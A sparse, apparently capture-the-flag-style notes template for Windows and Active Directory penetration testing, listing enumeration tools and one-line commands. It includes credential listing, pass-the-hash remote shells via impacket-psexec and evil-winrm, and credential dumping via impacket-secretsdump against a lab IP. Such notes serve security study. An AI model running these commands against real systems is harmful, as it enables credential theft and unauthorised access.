# Description


# Objective


# Tools
We can use the [Get-WmiObject](https://docs.microsoft.com/en-us/powershell/module/microsoft.powershell.management/get-wmiobject?view=powershell-5.1) [cmdlet](https://docs.microsoft.com/en-us/powershell/scripting/developer/cmdlet/cmdlet-overview?view=powershell-7) to find information about the operating system. [Tutorial](https://adamtheautomator.com/get-wmiobject/)

[xfreerdp](https://www.freerdp.com/) for remote connections.

# Walkthrough

Enumeration

[winPEAS](https://github.com/carlospolop/PEASS-ng/tree/master/winPEAS)

Vulnerabilities

System

Network
* `net view /domain`

User info
* `net user /domain`
* `net user username`

Credentials
* `cmdkey /list`

Network

Files


Connections
* evil-winrm -u username -p password -i 10.10.10.179                                                           //username&password
* impacket-psexec domain.com/username@10.10.10.179 -hashes aad3b435b51404eeaad3b435b51404ee:823452073d75b9d1cf70ebdf86c7f98e  //username&hash
* impacket-wmiexec domain.com/username:password@10.10.10.179


Reconnnaissance
* impacket-secretsdump 'domain/username:password@10.10.10.179'
https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-with-bloodhound-on-kali-linux

